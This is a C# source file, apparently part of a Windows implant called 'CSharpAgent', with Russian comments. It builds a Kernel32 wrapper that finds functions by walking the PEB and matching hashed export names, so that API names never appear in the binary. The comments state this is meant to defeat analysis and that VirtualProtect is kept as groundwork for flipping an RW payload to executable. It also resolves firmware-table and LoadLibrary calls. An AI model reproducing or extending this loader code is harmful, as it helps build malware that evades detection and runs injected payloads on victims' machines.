using System;
using System.Runtime.InteropServices;

namespace CSharpAgent
{
    internal class Kernel32
    {
        // Имена Win32-API не входят в бинарь ни литералами, ни идентификаторами (R8.5 + F-1,
        // 2026-11-26): бинарь несёт хеш-константы и нейтральные имена; соответствие живёт
        // только в этом комментарии.
        //   HashChangeMemoryProtection  = HashString("VirtualProtect")           — задел под RW→RX payload (гл. 12 §12.4)
        //   HashSyncCodeCache           = HashString("FlushInstructionCache")
        //   HashReadFirmwareTable       = HashString("GetSystemFirmwareTable")
        //   HashLoadModule              = HashString("LoadLibraryW")
        //   HashQueryNativeSystemInfo   = HashString("GetNativeSystemInfo")
        // OQ-2 (2026-11-18): удалены мёртвые GetProcAddress (резолв делает сам PebWalker)
        // и — в NtdllApi — NtQuerySystemInformation/RtlAllocateHeap/RtlFreeHeap.
        // Git-история хранит их, если R9 попросит обратно.
        private const uint HashChangeMemoryProtection  = 0xB4295FD9u;
        private const uint HashSyncCodeCache           = 0x1B3891E9u;
        private const uint HashReadFirmwareTable       = 0x976BBC1Bu;
        private const uint HashLoadModule              = 0xA73ADCBDu;
        private const uint HashQueryNativeSystemInfo   = 0x68DB9E09u;

        public delegate bool ChangeMemoryProtectionDelegate(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
        public delegate bool SyncCodeCacheDelegate(IntPtr hProcess, IntPtr lpBaseAddress, UIntPtr dwSize);
        public delegate uint ReadFirmwareTableDelegate(uint firmwareTableProviderSignature, uint firmwareTableID, byte[] firmwareTableBuffer, uint size);

        [UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
        public delegate IntPtr LoadModuleDelegate(string lpLibFileName);
        public delegate void QueryNativeSystemInfoDelegate(ref NativeSystemInfo lpSystemInfo);

        // Read-only fields ensure immutability and prevent accidental overwriting
        public readonly ChangeMemoryProtectionDelegate ChangeMemoryProtection; // задел RW→RX, единственный «мёртвый, но намеренный»
        public readonly SyncCodeCacheDelegate SyncCodeCache;
        public readonly ReadFirmwareTableDelegate ReadFirmwareTable;
        public readonly LoadModuleDelegate LoadModule;
        public readonly QueryNativeSystemInfoDelegate QueryNativeSystemInfo;

        public readonly IntPtr ModuleHandle;

        private static Kernel32 cachedKernel;

        private Kernel32(
            IntPtr moduleHandle,
            ChangeMemoryProtectionDelegate changeMemoryProtection,
            SyncCodeCacheDelegate syncCodeCache,
            ReadFirmwareTableDelegate readFirmwareTable,
            LoadModuleDelegate loadModule,
            QueryNativeSystemInfoDelegate queryNativeSystemInfo)
        {
            ModuleHandle = moduleHandle;
            ChangeMemoryProtection = changeMemoryProtection;
            SyncCodeCache = syncCodeCache;
            ReadFirmwareTable = readFirmwareTable;
            LoadModule = loadModule;
            QueryNativeSystemInfo = queryNativeSystemInfo;
        }

        /// <summary>
        /// Atomically resolves module and exports using the Factory Pattern.
        /// Fully compatible with .NET Framework 2.0+ via non-generic marshalling.
        /// </summary>
        public static bool TryCreateKernel32(out Kernel32 instance)
        {
            if (cachedKernel != null)
            {
                instance = cachedKernel;
                return true;
            }

            instance = null;

            IntPtr moduleHandle = PebWalker.ResolveModuleFromPeb("kernel32.dll");
            if (moduleHandle == IntPtr.Zero)
            {
                return false;
            }

            IntPtr ptrChangeMemoryProtection  = PebWalker.ResolveExportByHash(moduleHandle, HashChangeMemoryProtection);
            IntPtr ptrSyncCodeCache           = PebWalker.ResolveExportByHash(moduleHandle, HashSyncCodeCache);
            IntPtr ptrReadFirmwareTable       = PebWalker.ResolveExportByHash(moduleHandle, HashReadFirmwareTable);
            IntPtr ptrLoadModule              = PebWalker.ResolveExportByHash(moduleHandle, HashLoadModule);
            IntPtr ptrQueryNativeSystemInfo   = PebWalker.ResolveExportByHash(moduleHandle, HashQueryNativeSystemInfo);

            if (ptrChangeMemoryProtection == IntPtr.Zero ||
                ptrSyncCodeCache == IntPtr.Zero ||
                ptrReadFirmwareTable == IntPtr.Zero ||
                ptrLoadModule == IntPtr.Zero ||
                ptrQueryNativeSystemInfo == IntPtr.Zero)
            {
                return false;
            }

            var changeMemoryProtection = (ChangeMemoryProtectionDelegate)Marshal.GetDelegateForFunctionPointer(
                ptrChangeMemoryProtection, typeof(ChangeMemoryProtectionDelegate));
            var syncCodeCache = (SyncCodeCacheDelegate)Marshal.GetDelegateForFunctionPointer(
                ptrSyncCodeCache, typeof(SyncCodeCacheDelegate));
            var readFirmwareTable = (ReadFirmwareTableDelegate)Marshal.GetDelegateForFunctionPointer(
                ptrReadFirmwareTable, typeof(ReadFirmwareTableDelegate));
            var loadModule = (LoadModuleDelegate)Marshal.GetDelegateForFunctionPointer(
                ptrLoadModule, typeof(LoadModuleDelegate));
            var queryNativeSystemInfo = (QueryNativeSystemInfoDelegate)Marshal.GetDelegateForFunctionPointer(
                ptrQueryNativeSystemInfo, typeof(QueryNativeSystemInfoDelegate));

            cachedKernel = new Kernel32(
                moduleHandle,
                changeMemoryProtection,
                syncCodeCache,
                readFirmwareTable,
                loadModule,
                queryNativeSystemInfo
            );

            instance = cachedKernel;
            return true;
        }
    }
}
